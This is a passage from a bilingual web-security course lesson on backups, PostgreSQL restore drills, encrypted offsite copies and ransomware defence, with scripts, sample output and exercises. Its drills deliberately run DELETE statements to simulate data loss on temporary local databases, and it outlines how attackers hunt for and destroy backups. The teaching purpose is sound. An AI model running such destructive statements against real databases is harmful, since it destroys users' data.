<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Check hash, decrypt</span><span class="lz-d">If wrong, stop and raise an alert.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Load into an empty place</span><span class="lz-d">New database, temporary machine. Never over production.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Question the data</span><span class="lz-d">Row counts, money totals, newest record, try logging in through the app.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Write it down</span><span class="lz-d">Date, who, actual time taken (compare with RTO), where you stumbled.</span></div>
</div>

<h3>8. Doing it for real with PostgreSQL (Demos 5 and 6)</h3>
<p>First list everything needed to rebuild the site on a blank machine:</p>
<table><thead><tr><th>Component</th><th>How to back it up</th></tr></thead><tbody>
<tr><td>PostgreSQL database</td><td><code>pg_dump -Fc</code> per database; add <code>pg_dumpall --globals-only</code> because <code>pg_dump</code> does not export roles (database accounts)</td></tr>
<tr><td>User uploads</td><td>Versioned copy from the volume or object storage</td></tr>
<tr><td><code>.env</code>, keys, certificates</td><td>Secret vault, apart from the dumps</td></tr>
<tr><td>nginx and compose config, code</td><td>Git (without secrets)</td></tr>
<tr><td>Redis</td><td>If it is only a cache you can skip it; if it holds real data (queues, sessions) look at RDB/AOF — Redis's two ways of persisting to disk</td></tr>
</tbody></table>
<p>Demo 5 needs the PostgreSQL tools installed (<code>initdb</code>, <code>pg_ctl</code>, <code>pg_dump</code> on PATH); on Windows run it in WSL. Run it as a normal user, not root. The script builds a temporary database cluster on <code>127.0.0.1:18540</code>, then stops and deletes it.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Demo 5: pg_dump -&gt; pg_restore drill on a TEMPORARY PostgreSQL cluster (127.0.0.1:18540 only).
set -eu
export LC_ALL=C
WORK=$(mktemp -d)
export PGHOST=127.0.0.1 PGPORT=18540 PGUSER=postgres
cleanup() { pg_ctl -D "$WORK/data" -m fast stop &gt;/dev/null 2&gt;&amp;1 || true; rm -rf "$WORK"; }
trap cleanup EXIT

initdb -D "$WORK/data" -U postgres --auth=trust &gt;/dev/null
pg_ctl -D "$WORK/data" -l "$WORK/log" -w &#92;
  -o "-p 18540 -c listen_addresses=127.0.0.1 -c unix_socket_directories=''" start &gt;/dev/null

createdb shop
psql -q -d shop -v ON_ERROR_STOP=1 &lt;&lt;'SQL'
CREATE TABLE orders (id serial PRIMARY KEY, total int NOT NULL);
INSERT INTO orders (total) SELECT g * 1000 FROM generate_series(1, 200) g;
SQL
check() { psql -At -d "$1" -c "SELECT count(*) || ' rows, sum=' || coalesce(sum(total), 0) FROM orders"; }

echo "source : $(check shop)"
pg_dump -Fc -f "$WORK/shop.dump" shop
echo "toc    : $(pg_restore -l "$WORK/shop.dump" | grep -c 'TABLE DATA') table(s) with data"

psql -q -d shop -c 'DELETE FROM orders'          # "incident": someone deletes everything
echo "damaged: $(check shop)"

createdb shop_restore                            # restore into a NEW database, not over prod
pg_restore --exit-on-error --no-owner -d shop_restore "$WORK/shop.dump"
echo "restore: $(check shop_restore)"

head -c 1500 "$WORK/shop.dump" &gt; "$WORK/cut.dump"   # an upload that was cut off halfway
createdb cut_restore
if pg_restore --exit-on-error -d cut_restore "$WORK/cut.dump" 2&gt;"$WORK/err"; then
  echo "cut    : restored (unexpected)"
else
  echo "cut    : pg_restore failed, exit=$?"
  head -n 1 "$WORK/err"
fi</code></pre>
<pre><code class="language-bash">bash chay/sec-9-4-sao-luu/05-pg-drill.sh</code></pre>
<div class="out">source : 200 rows, sum=20100000
toc    : 1 table(s) with data
damaged: 0 rows, sum=0
restore: 200 rows, sum=20100000
cut    : pg_restore failed, exit=1
pg_restore: error: could not read from input file: end of file</div>
<p>Three things to remember. <code>pg_dump</code> produces a <strong>consistent</strong> export even while the database is in use, and does not block readers or writers — so do not copy a running data directory by hand. By default <code>pg_restore</code> <strong>continues after errors</strong> and only counts them at the end, so a drill needs <code>--exit-on-error</code>. A truncated dump can sit there with a nice name until the day you load it.</p>
<p>Demo 6 shows the most common trap in cron scripts. <code>a | b</code> (a pipe) by default returns only the exit code of <code>b</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Demo 6: the dump fails but the pipeline still reports success.
WORK=$(mktemp -d)
fake_dump() { echo "pg_dump: error: connection refused" &gt;&amp;2; return 1; }

fake_dump 2&gt;/dev/null | gzip &gt; "$WORK/a.sql.gz"
echo "without pipefail: exit=$? size=$(wc -c &lt; "$WORK/a.sql.gz" | tr -d ' ') bytes"

set -o pipefail
fake_dump 2&gt;/dev/null | gzip &gt; "$WORK/b.sql.gz"
echo "with pipefail   : exit=$?"
rm -rf "$WORK"</code></pre>
<div class="out">without pipefail: exit=0 size=20 bytes
with pipefail   : exit=1</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "the cron job is green every night, so the backup is fine".</strong> The dump fails, <code>gzip</code> still compresses "nothing" into 20 bytes and reports success. Avoid it with <code>set -euo pipefail</code>, a size check, an alert when the success signal is <em>missing</em>, and regular restore drills.</p></div>
<p>Skeleton of a nightly script for a Docker Compose site (this block is not run in the lesson; same idea as Demos 5 and 6; service <code>db</code>, user <code>app</code> and remote <code>offsite</code> are examples):</p>
<p>Before the first run: create the key pair on your own computer (not the VPS), copy only the public key to <code>/etc/myapp/backup.pub</code>, then <strong>compare the fingerprint</strong> with the one on your computer. With a wrong or swapped key you are encrypting for somebody else.</p>
<pre><code class="language-bash">gpg --show-keys --fingerprint /etc/myapp/backup.pub</code></pre>
<pre><code class="language-bash">#!/usr/bin/env bash
set -euo pipefail
umask 077                                   <span class="tok-comment"># new files readable by the owner only</span>
cd /srv/myapp
mkdir -p /var/backups/myapp
stamp=$(date -u +%Y%m%dT%H%M%SZ)            <span class="tok-comment"># a new name every night, no overwriting</span>
dir=/var/backups/myapp
key=/etc/myapp/backup.pub                   <span class="tok-comment"># the PUBLIC key; the decryption key lives elsewhere</span>

docker compose exec -T db pg_dump -U app -Fc shop |
  gpg --batch --recipient-file "$key" --encrypt --output "$dir/shop-$stamp.dump.gpg"

<span class="tok-comment"># roles and their password hashes: must be encrypted; -U is your superuser</span>
docker compose exec -T db pg_dumpall -U postgres --globals-only |
  gpg --batch --recipient-file "$key" --encrypt --output "$dir/globals-$stamp.sql.gpg"

<span class="tok-comment"># relative file names, so the restore machine can verify them</span>
(cd "$dir" &amp;&amp; sha256sum "shop-$stamp.dump.gpg" "globals-$stamp.sql.gpg" &gt; "manifest-$stamp.sha256")

rclone copy "$dir/shop-$stamp.dump.gpg" offsite:myapp-backups/     <span class="tok-comment"># remote store with delete protection on</span>
rclone copy "$dir/globals-$stamp.sql.gpg" offsite:myapp-backups/
rclone copy "$dir/manifest-$stamp.sha256" offsite:myapp-manifests/ <span class="tok-comment"># a separate bucket for manifests</span></code></pre>
<p><code>--recipient-file</code> reads the public key straight from the file. If you <code>gpg --import</code> it and use <code>--recipient</code>, a freshly imported key that has not been marked trusted makes gpg stop and ask; cron has no terminal to answer on (<code>cannot open '/dev/tty'</code>, exit code 2) and no backup is created.</p>
<p>This script backs up <strong>only</strong> the database and roles. User uploads and <code>.env</code> need another path, as in the table above (versioned copy; secret vault). The <code>offsite</code> key needs the permissions described in section 5, and both buckets need delete protection.</p>
<p>Public-key encryption (each pair has a public key that locks and a private key that opens) means an attacker on the VPS can create new backups but cannot read the old ones.</p>
<p><strong>Restoring the very copy this script made.</strong> Do it on a drill machine that holds the private key, not on the VPS. It needs <code>rclone</code> (with a read key), <code>gpg</code>, PostgreSQL tools no older than those that made the dump, and an empty PostgreSQL to load into (set <code>PGHOST</code>, <code>PGUSER</code> accordingly). This block uses example remotes, so it is not run verbatim in the lesson.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
set -euo pipefail
umask 077
stamp=20261206T020000Z                      <span class="tok-comment"># pick the timestamp of the copy to restore</span>
work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT                  <span class="tok-comment"># remove the plaintext however the script exits</span>
cd "$work"

rclone copy "offsite:myapp-backups/shop-$stamp.dump.gpg" .
rclone copy "offsite:myapp-backups/globals-$stamp.sql.gpg" .
rclone copy "offsite:myapp-manifests/manifest-$stamp.sha256" .
sha256sum -c "manifest-$stamp.sha256"       <span class="tok-comment"># a wrong hash stops the script here</span>

gpg --decrypt --output shop.dump "shop-$stamp.dump.gpg"   <span class="tok-comment"># only this machine has the PRIVATE key</span>
createdb shop_restore
pg_restore --exit-on-error --no-owner -d shop_restore shop.dump
psql -d shop_restore -c 'SELECT count(*), max(created_at) FROM orders'</code></pre>
<p><code>trap … EXIT</code> removes the temporary folder, and with it the plaintext, even if a command fails halfway. The <code>shop_restore</code> database still holds real data: run <code>dropdb shop_restore</code> when you are done.</p>
<p><strong>If <code>pg_restore</code> reports <code>role "…" does not exist</code></strong> (from GRANT statements: this machine does not have that role yet), do not type the role-loading command by hand after the script has stopped. By then <code>trap</code> has deleted the temporary folder along with the <code>globals-…sql.gpg</code> file, and <code>$stamp</code> is not set in your shell either. The half-restored <code>shop_restore</code> database is still there, so an immediate rerun fails at <code>createdb</code>. Take three steps:</p>
<ol>
<li>Drop the half-restored database: <code>dropdb shop_restore</code>.</li>
<li>Add the role-loading line to the script, <strong>just before</strong> <code>createdb shop_restore</code>:
<pre><code class="language-bash">gpg --decrypt "globals-$stamp.sql.gpg" | psql -d postgres   # the added line
createdb shop_restore</code></pre></li>
<li>Run the <strong>whole script</strong> again.</li>
</ol>
<p>When you are really rebuilding a new machine, use that same line in that same place. <code>psql</code> may complain that a role already exists (<code>postgres</code>, or one loaded on an earlier attempt): that is normal; read any other error carefully.</p>
<p><strong>What if your RPO is a few minutes?</strong> A nightly dump is not enough. The PostgreSQL documentation also notes that, except in simple cases, <code>pg_dump</code> is generally not the right choice for regular backups of production databases. The next step is <strong>PITR — Point-in-Time Recovery</strong>: a base backup plus continuous archiving of the <strong>WAL (PostgreSQL's write-ahead log)</strong>, then "replaying" up to just before the destructive statement. Study it in the <a href="/courses/postgresql">PostgreSQL course</a>.</p>

<h3>9. Real incident: GitLab, 31 January 2017</h3>
<p>According to GitLab's own public postmortem: an engineer meant to wipe data on the standby database but ran the command on the <strong>primary</strong>. Then they found the fallbacks had holes:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Daily pg_dump to S3</div><div class="lz-nsub">The bucket was empty: the wrong pg_dump version (9.2 against PostgreSQL 9.6) made it fail.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Failure emails</div><div class="lz-nsub">Rejected for lack of DMARC (an email authentication mechanism), so nobody knew backups were failing.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Azure disk snapshots and the standby</div><div class="lz-nsub">Snapshots were not enabled for database servers; the standby's data had been wiped during resynchronisation.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">What saved them</div><div class="lz-nsub">An LVM (Linux disk management layer) snapshot taken by hand about 6 hours earlier. Copying the data took about 18 hours.</div></div></div>
</div>
<p>This was not an attack, but it is a complete lesson for ransomware: data written after the snapshot was lost, and "we have several backup mechanisms" is not the same as "we have one that has been tested".</p>

<h3>10. When you have been encrypted, and how to notice early</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Contain</span><span class="lz-t">Disconnect infected machines, block access to the backup store</span><span class="lz-d">Preserve evidence as in Lesson 9.3; do not rush to wipe the machine.</span></div>
<div class="lz-step"><span class="lz-k">Pick the point</span><span class="lz-t">Find when the attacker got in</span><span class="lz-d">Choose a copy from before that point, not simply the newest one.</span></div>
<div class="lz-step"><span class="lz-k">Rebuild clean</span><span class="lz-t">New machine, build from trusted source</span><span class="lz-d">Never restore onto the infected machine: a backdoor may remain.</span></div>
<div class="lz-step"><span class="lz-k">Rotate, patch</span><span class="lz-t">Rotate every secret, close the way in</span><span class="lz-d">Only then reopen, and communicate the facts.</span></div>
</div>
<p><strong>Detection and testing:</strong></p>
<ul>
<li><strong>Dead man's switch (alert on silence)</strong>: a successful backup job sends a signal; if none arrives in time, alert.</li>
<li>Alert when a new copy's size differs sharply from previous ones, or on bulk deletions in the store (see <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Lesson 9.2</a>).</li>
<li>Test permissions by hand on your own test store: using the web server's key, try delete and overwrite as in Demo 4. It must be refused, or the old version must survive.</li>
<li>Tools people use: <code>pgBackRest</code> or <code>Barman</code> (PostgreSQL), <code>restic</code> or <code>BorgBackup</code> (files), plus the cloud provider's backup service.</li>
</ul>

<h3>11. The right way versus the NOT-ENOUGH way</h3>
<table><thead><tr><th>Not enough (feels enough)</th><th>Why it fails</th><th>Do this</th></tr></thead><tbody>
<tr><td>We have a replica</td><td>Deletions are replicated too</td><td>A replica <em>and</em> versioned backups</td></tr>
<tr><td>Dump into <code>/var/backups</code> on the same VPS</td><td>Lose the machine, lose both</td><td>Add a copy elsewhere under another account</td></tr>
<tr><td>Upload to the cloud with an all-powerful key</td><td>An attacker on the VPS can delete it</td><td>Minimal key plus delete protection, or pull</td></tr>
<tr><td>Always write to <code>latest.dump</code></td><td>A bad copy overwrites the good one</td><td>Timestamped names with retention</td></tr>
<tr><td>Relax because the file is listed</td><td>Empty, truncated and stale files have names too</td><td>Restore and question the data</td></tr>
<tr><td>Encrypt, keep the key next to the backup</td><td>Leaked together, lost together</td><td>Keep the key apart, with a spare</td></tr>
</tbody></table>
<p><strong>Advanced variants interviewers like:</strong> <em>full</em> backups (everything), <em>incremental</em> (changes since the last backup), <em>differential</em> (changes since the last full). Incremental saves space but restoring means assembling the whole chain: break one link and it is cut. There are also PITR, immutable storage, and crypto-shredding (destroying a key so encrypted backups become unreadable — used when personal data must be erased, see the <a href="/courses/privacy-data-law">data protection course</a>).</p>

<h3>12. What about Spring Boot?</h3>
<p>Database backups usually belong to the infrastructure layer (cron, tools), not inside the web app — if the app is compromised, the backup key leaks with it. What Spring does well is <strong>verifying a restored copy</strong>. The block below is not run in the lesson; same idea as Demo 3. <code>@SpringBootTest</code> is an annotation (a Java marker) telling JUnit to start the Spring application for the test; <code>@Test</code> marks one test case; <code>Long.class</code> states the expected result type.</p>
<pre><code class="language-java">// Run with spring.datasource.url pointing at the JUST-RESTORED database (not prod)
@SpringBootTest
class RestoreDrillTest {
  @Autowired JdbcTemplate jdbc;

  @Test
  void restoredDataIsFreshAndComplete() {
    Long rows = jdbc.queryForObject("SELECT count(*) FROM orders", Long.class);
    Boolean fresh = jdbc.queryForObject(
        "SELECT max(created_at) &gt; now() - interval '24 hours' FROM orders", Boolean.class);
    assertTrue(rows != null &amp;&amp; rows &gt; 0);
    assertEquals(Boolean.TRUE, fresh);
  }
}</code></pre>
<p>Remember to switch off <code>@Scheduled</code> jobs and real email or payment settings in the drill profile, or your practice copy will send mail to real users.</p>

<h3>How companies do it</h3>
<p>There is usually a document with RPO/RTO per system, an owner, and a drill schedule. During your internship you can ask:</p>
<ul>
<li>☐ What is backed up, how often, and for how long is it kept?</li>
<li>☐ Where are the copies and who can delete them? Is there an immutable or offline one?</li>
<li>☐ Where is the decryption key, and what if its holder leaves?</li>
<li>☐ When was the last restore drill and how long did it take?</li>
<li>☐ Who gets alerted when the backup job fails?</li>
<li>☐ Before a risky migration, is there a snapshot and a rollback plan?</li>
</ul>
<p>As an intern: never run a restore against a live environment without approval, and check the host name in your prompt before any delete command.</p>

<h3>Interviewers will ask</h3>
<p><strong>1. "We already have a replica; do we still need backups?"</strong> Yes. A replica protects against a dead machine; it copies deletions too. A backup lets you go back in time.</p>
<p><strong>2. "How do you know a backup is usable?"</strong> Restore regularly into an isolated environment, check figures and freshness automatically, measure time against RTO, alert when the job goes silent.</p>
<p><strong>3. "How do you protect backups from ransomware?"</strong> Several copies following 3-2-1, at least one offline or immutable, server keys with as few permissions as possible (no bucket configuration changes), bucket lock or Object Lock against delete and overwrite, long enough retention, and drills.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run Demo 1 and Demo 3 in <code>chay/sec-9-4-sao-luu/</code>. Write one sentence explaining why <code>stale.db</code> is rejected despite having the same size as <code>good.db</code>.</li>
<li>In a copy of <code>03-restore-drill.mjs</code>, change <code>RPO_HOURS</code> to <code>24</code> and predict the result before running.</li>
<li>In that same copy, create a fifth file: a fresh copy where you ran <code>DELETE FROM users WHERE id = 2</code>, and add it to the <code>results</code> array. The check must catch orphaned orders.</li>
<li>In a copy of <code>04-delete-guard.mjs</code>, add an attempt to <code>GET db-mon.enc</code> with the stolen key; the fixed run must answer <code>403</code>.</li>
<li>Write one page for your own project: RPO, RTO, where copies live, who can delete them, date of the first drill.</li>
</ol><p><strong>Done when:</strong> in step 2 <code>stale.db</code> turns into <code>PASS</code>; in step 3 an error line contains <code>orders without a user</code>; in step 4 you see <code>403 read denied</code> in the fixed section.</p></div>

<p><strong>Solutions (read after trying).</strong></p>
<p><strong>Step 1:</strong> Demo 3 prints <code>passed 1/4</code>. <code>stale.db</code> is rejected because the check reads the <em>content</em>: its newest order is 20 hours old, beyond the 6-hour RPO. The sizes match because SQLite allocates the file in fixed-size pages, so fewer rows can still occupy the same number of pages.</p>
<p><strong>Step 2:</strong> 20 hours is no longer more than 24, so <code>stale.db</code> becomes <code>PASS</code> and the total is <code>passed 2/4</code>. The file is still missing 19 orders: by widening the RPO you are accepting that loss.</p>
<p><strong>Step 3</strong> (keeping <code>RPO_HOURS = 24</code>): replace the <code>const results</code> line with the block below. Copy <code>good.db</code> to a new file, open it writable (no <code>readOnly</code>), delete, close, and do all of that <em>before</em> <code>drill</code> runs.</p>
<pre><code class="language-javascript">fs.copyFileSync(file('good.db'), file('orphan.db'));
const o = new DatabaseSync(file('orphan.db'));      <span class="tok-comment">// opened writable</span>
o.exec('DELETE FROM users WHERE id = 2');
o.close();

const results = ['good.db', 'empty.db', 'error.db', 'stale.db', 'orphan.db'].map(drill);</code></pre>
<p>The lines to look at in the output:</p>
<div class="out">PASS stale.db  size=12288 rows=11 under1s=true
FAIL orphan.db size=12288 rows=30 under1s=true
     - 15 orders without a user
passed 2/5</div>
<p>There are 15 orphans because the 30 orders are split evenly between the two users.</p>
<p><strong>Step 4:</strong> add one line to the <code>attempts</code> array:</p>
<pre><code class="language-javascript">    ['DELETE', 'db-tue.enc'],
    ['GET', 'db-mon.enc'],                          <span class="tok-comment">// try reading with the stolen key</span></code></pre>
<p>The first line is from the vulnerable section, the second from the fixed one:</p>
<div class="out">  GET    db-mon.enc -&gt; 200 read ok
  GET    db-mon.enc -&gt; 403 read denied</div>
<p><strong>Step 5</strong> has no single right answer. Example: "RPO 24 hours, RTO 4 hours; near copy on the VPS, far copy in an R2 bucket with a 30-day bucket lock; only the administrator account can remove the rule; first drill: this Sunday".</p>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Backup / Restore</span><span class="v">Making a separate copy of data / bringing data back from it.</span></div>
<div class="kv"><span class="k">Ransomware</span><span class="v">Software that encrypts data to demand payment.</span></div>
<div class="kv"><span class="k">RPO / RTO</span><span class="v">Limits on data you may lose and time you may be down.</span></div>
<div class="kv"><span class="k">Offline backup</span><span class="v">A copy not connected to the running system.</span></div>
<div class="kv"><span class="k">Immutable storage</span><span class="v">A store that refuses overwrite or delete during the lock period.</span></div>
<div class="kv"><span class="k">Restore drill</span><span class="v">A practice restore into an isolated place, with data checks.</span></div>
<div class="kv"><span class="k">PITR</span><span class="v">Base backup plus WAL, replayed up to a chosen moment.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Choose RPO and RTO first, then tools and schedule.</li>
<li>Sync, replicas, RAID and volumes do not replace versioned backups.</li>
<li>Keep 3-2-1 plus at least one offline or immutable copy.</li>
<li>A compromised web server must not be able to delete, overwrite or read old backups.</li>
<li>Encrypt backups, keep keys apart, check hashes.</li>
<li>Only a successful practice restore proves a backup is usable.</li>
</ul>
<a class="link-card" href="https://www.ncsc.gov.uk/blog-post/offline-backups-in-an-online-world" target="_blank" rel="noopener">
  <span class="lc-ico">🇬🇧</span>
  <span class="lc-body"><span class="lc-title">NCSC — Offline backups in an online world</span><span class="lc-sub">Explains 3-2-1, offline copies, access control on the store and regular testing.</span></span>
</a>
<a class="link-card" href="https://www.postgresql.org/docs/current/backup.html" target="_blank" rel="noopener">
  <span class="lc-ico">🐘</span>
  <span class="lc-body"><span class="lc-title">PostgreSQL — Backup and Restore</span><span class="lc-sub">The official approaches: SQL dump, file-level copy, continuous WAL archiving (PITR).</span></span>
</a>
<a class="link-card" href="https://www.postgresql.org/docs/current/app-pgrestore.html" target="_blank" rel="noopener">
  <span class="lc-ico">♻️</span>
  <span class="lc-body"><span class="lc-title">PostgreSQL — pg_restore</span><span class="lc-sub">Look up options such as --exit-on-error, --single-transaction and --list.</span></span>
</a>
<a class="link-card" href="https://about.gitlab.com/blog/2017/02/10/postmortem-of-database-outage-of-january-31/" target="_blank" rel="noopener">
  <span class="lc-ico">📓</span>
  <span class="lc-body"><span class="lc-title">GitLab — Postmortem of the January 31 database outage</span><span class="lc-sub">See how several backup mechanisms failed at once.</span></span>
</a>
<a class="link-card" href="https://docs.aws.amazon.com/AmazonS3/latest/userguide/object-lock.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">Amazon S3 — Object Lock</span><span class="lc-sub">The difference between governance mode and compliance mode.</span></span>
</a>
<a class="link-card" href="https://developers.cloudflare.com/r2/buckets/bucket-locks/" target="_blank" rel="noopener">
  <span class="lc-ico">🪣</span>
  <span class="lc-body"><span class="lc-title">Cloudflare R2 — Bucket locks</span><span class="lc-sub">Set retention that blocks deletion and overwrite; see how rules are removed.</span></span>
</a>
<a class="link-card" href="https://attack.mitre.org/techniques/T1490/" target="_blank" rel="noopener">
  <span class="lc-ico">🎯</span>
  <span class="lc-body"><span class="lc-title">MITRE ATT&amp;CK T1490 — Inhibit System Recovery</span><span class="lc-sub">How attackers destroy your means of recovery.</span></span>
</a>
<a class="link-card" href="https://www.nomoreransom.org/" target="_blank" rel="noopener">
  <span class="lc-ico">🗝️</span>
  <span class="lc-body"><span class="lc-title">No More Ransom</span><span class="lc-sub">Free decryption tools for some ransomware families.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 9 · Bài 9.4 · Sao lưu và mã độc tống tiền</span>
<h2>Bản sao lưu chưa từng khôi phục thử thì mới chỉ là một lời hy vọng</h2>
<p class="lead">Nếu tối nay toàn bộ cơ sở dữ liệu (database) trên VPS của bạn bị xoá hoặc bị khoá đòi tiền chuộc, bạn lấy lại được tới thời điểm nào, mất bao lâu, và làm sao biết trước là làm được? Học xong bài này bạn tự chạy được 6 thí nghiệm nhỏ: thấy vì sao "đồng bộ" không phải sao lưu, mã hoá và kiểm bản sao, diễn tập khôi phục (restore drill), và chặn kẻ chiếm máy chủ xoá luôn bản sao.</p>

<h3>1. Sao lưu là gì, và hai con số phải quyết trước: RPO và RTO</h3>
<p>Liên tưởng đời thường: bạn photo công chứng bằng tốt nghiệp và cất ở nhà bố mẹ. Bản gốc cháy thì bạn vẫn còn một bản <strong>ở chỗ khác</strong>, <strong>không đổi theo bản gốc</strong>, và <strong>đọc được</strong>. <strong>Backup (bản sao lưu)</strong> của phần mềm cần đúng ba điều đó. <strong>Restore (khôi phục)</strong> là chiều ngược lại: dựng dữ liệu sống lại từ bản sao.</p>
<p>Ở <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Bài 9.3</a> bạn đã học cách cách ly và xoay khoá. Bước "khôi phục" trong quy trình đó chỉ làm được nếu bạn đã chuẩn bị từ ngày bình thường. Trước khi viết một dòng script, hãy trả lời hai câu:</p>
<div class="kv-grid">
<div class="kv"><span class="k">RPO — Recovery Point Objective (mốc dữ liệu chấp nhận mất)</span><span class="v">"Được phép mất tối đa bao nhiêu giờ dữ liệu?" RPO 24 giờ thì sao lưu mỗi đêm là đủ; RPO 5 phút thì không.</span></div>
<div class="kv"><span class="k">RTO — Recovery Time Objective (thời gian khôi phục cho phép)</span><span class="v">"Web được phép chết bao lâu?" Chỉ đo được bằng cách khôi phục thử và bấm giờ.</span></div>
</div>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">02:00</span><span class="lz-t">Bản sao cuối cùng</span><span class="lz-d">Cron (bộ hẹn giờ chạy lệnh) tạo bản sao lưu đêm.</span></div>
<div class="lz-step"><span class="lz-k">15:00</span><span class="lz-t">Sự cố</span><span class="lz-d">Dữ liệu bị xoá. Đơn hàng từ 02:00 đến 15:00 không nằm trong bản sao nào: mất thật 13 giờ (so với RPO).</span></div>
<div class="lz-step"><span class="lz-k">19:00</span><span class="lz-t">Web sống lại</span><span class="lz-d">Tìm tệp, tải về, nạp, kiểm, mở lại: chết 4 giờ (so với RTO).</span></div>
</div>
<p>Tình huống ở trường: nhóm SWP391 để database trên máy của một bạn. Sát ngày bảo vệ, bạn đó đổ nước vào laptop. Code còn trên Git, nhưng dữ liệu demo nhập tay cả tuần thì không. Đó là RPO "một tuần" mà không ai chủ động chọn.</p>
<p>Những thứ làm mất dữ liệu không chỉ có hacker:</p>
<table><thead><tr><th>Chuyện xảy ra</th><th>Ví dụ</th><th>Bản sao cần có tính chất gì</th></tr></thead><tbody>
<tr><td>Người xoá nhầm</td><td><code>DELETE</code> thiếu <code>WHERE</code>, chạy lệnh nhầm máy</td><td>Giữ nhiều phiên bản theo thời gian</td></tr>
<tr><td>Phần mềm ghi sai</td><td>Migration (script đổi cấu trúc bảng) làm hỏng cột</td><td>Có bản trước lúc triển khai</td></tr>
<tr><td>Mất cả máy</td><td>Hỏng đĩa, bị khoá tài khoản VPS</td><td>Nằm ở nơi khác, tài khoản khác</td></tr>
<tr><td>Kẻ xấu chiếm máy</td><td>Mã độc tống tiền, xoá phá</td><td>Máy bị chiếm <strong>không</strong> sửa hay xoá được bản sao</td></tr>
</tbody></table>

<h3>2. Tư duy mã độc tống tiền: kẻ tấn công nhắm vào đường lui của bạn</h3>
<p><strong>Ransomware (mã độc tống tiền)</strong> là phần mềm mã hoá dữ liệu của bạn rồi đòi tiền để đưa khoá giải mã. Liên tưởng: kẻ trộm không bê két đi, mà thay ổ khoá két rồi bán cho bạn chìa mới. Mã hoá bản thân không xấu (bạn sẽ dùng nó ở mục 6); xấu là <em>ai giữ khoá</em>.</p>
<p>Bộ danh mục kỹ thuật tấn công <strong>MITRE ATT&amp;CK</strong> tách hai hành vi: <code>T1486 Data Encrypted for Impact</code> (mã hoá dữ liệu để gây hại) và <code>T1490 Inhibit System Recovery</code> (phá khả năng khôi phục, như xoá bản sao lưu). Nghĩa là: hãy giả định kẻ tấn công <strong>đi tìm bản sao của bạn trước</strong>.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Lọt vào</span><span class="lz-d">Mật khẩu bị lộ, cổng database mở ra Internet, lỗ chưa vá, tệp đính kèm lừa đảo.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Thăm dò và leo quyền</span><span class="lz-d">Đọc <code>.env</code>, script cron, tìm khoá tới kho sao lưu.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Lấy cắp dữ liệu</span><span class="lz-d">Nhiều nhóm tải dữ liệu đi để doạ công bố (tống tiền kép).</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Phá đường lui</span><span class="lz-d">Xoá hoặc mã hoá các bản sao mà máy bị chiếm với tới được.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Mã hoá và đòi tiền</span><span class="lz-d">Lúc này nạn nhân mới biết.</span></div>
</div>
<p><strong>Sự cố thật — WannaCry, tháng 5/2017:</strong> mã độc tống tiền tự lây giữa các máy Windows qua lỗ hổng trong giao thức chia sẻ tệp SMBv1 (<code>CVE-2017-0144</code>). Microsoft đã phát hành bản vá (MS17-010) từ tháng 3/2017, trước khi đợt lây nổ ra. Phòng: vá kịp thời, đóng dịch vụ không cần mở, và có bản sao mà máy nhiễm không với tới.</p>
<p><strong>Nếu bạn trả tiền thì sao?</strong> Không có gì bảo đảm nhận được khoá chạy được, và dữ liệu đã bị lấy đi thì vẫn nằm trong tay chúng. Trước khi tuyệt vọng, dự án <strong>No More Ransom</strong> có công cụ giải mã miễn phí cho <em>một số</em> họ mã độc. Còn sao lưu chỉ cứu được việc mất dữ liệu, <strong>không</strong> cứu được việc lộ dữ liệu.</p>

<h3>3. "Đồng bộ" không phải sao lưu (Demo 1)</h3>
<p>Chuẩn bị: Node 22.16 trở lên (Demo 2 và 3 dùng hàm <code>backup</code> của <code>node:sqlite</code>; từ 22.16 hoặc 23.8). Tạo thư mục <code>chay/sec-9-4-sao-luu/</code>, gõ từng tệp rồi chạy. Mọi script chỉ đụng tệp trong thư mục tạm do chính nó tạo. Với Node 22 bạn có thể thấy thêm dòng <code>ExperimentalWarning</code> — bình thường.</p>
<p><strong>Mirror (bản soi gương)</strong> giữ đích y hệt nguồn. <strong>Versioned backup (sao lưu có phiên bản)</strong> mỗi lần tạo một bản mới, bản cũ giữ nguyên.</p>
<pre><code class="language-javascript">// Demo 1: bản "đồng bộ" so với bản sao có phiên bản. Chỉ đụng tệp trong thư mục tạm do script tự tạo.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const root = fs.mkdtempSync(path.join(os.tmpdir(), 'bk-demo1-'));
const live = path.join(root, 'live');
const mirror = path.join(root, 'mirror');
const versions = path.join(root, 'versions');
for (const dir of [live, versions]) fs.mkdirSync(dir);
